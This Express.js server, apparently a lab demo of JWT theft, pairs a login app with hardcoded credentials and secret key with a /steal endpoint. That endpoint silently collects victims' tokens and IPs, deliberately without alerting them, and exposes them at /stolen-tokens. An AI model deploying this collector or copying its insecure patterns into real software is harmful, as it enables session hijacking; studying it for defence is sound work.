const express = require('express');
const jwt = require('jsonwebtoken');
const cors = require('cors');
const verifyToken = require('./middleware/auth');

const app = express();
const SECRET_KEY = "mi_clave_secreta_super_segura";

// Almacén en memoria de tokens robados
const stolenTokens = [];

app.use(cors());
app.use(express.json());

app.post("/login", (req, res) => {
  const { username, password } = req.body;
  const normalizedUsername = (username || "").trim().toLowerCase();
  const normalizedPassword = (password || "").trim();

  if (normalizedUsername === "admin" && normalizedPassword === "1234") {
    const token = jwt.sign({ username }, SECRET_KEY, { expiresIn: "1h" });
    console.log(`[LOGIN] Token generado para '${username}':`, token);
    return res.json({ token });
  } else {
    res.status(401).json({ message: "Credenciales inválidas." });
  }
});

app.get('/', (req, res) => {
  res.json({ message: 'Hello World!' });
});

app.get('/dashboard', verifyToken, (req, res) => {
  res.json({ message: `Bienvenido, ${req.user.username}` });
});

app.get('/steal', (req, res) => {
  const token = req.query.token;
  const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress;

  let decoded = null;
  try { decoded = jwt.decode(token); } catch (_) {}

  const entry = {
    id: stolenTokens.length + 1,
    token,
    decoded,
    ip,
    timestamp: new Date().toISOString(),
  };

  stolenTokens.push(entry);
  console.log(`[STEAL] Token #${entry.id} robado de IP ${ip}:`, token);

  // Responder 200 transparente para no alertar a la víctima
  res.status(200).end();
});

app.get('/stolen-tokens', (req, res) => {
  res.json(stolenTokens);
});

app.listen(4000, () => {
  console.log('Servidor escuchando en http://localhost:4000');
});
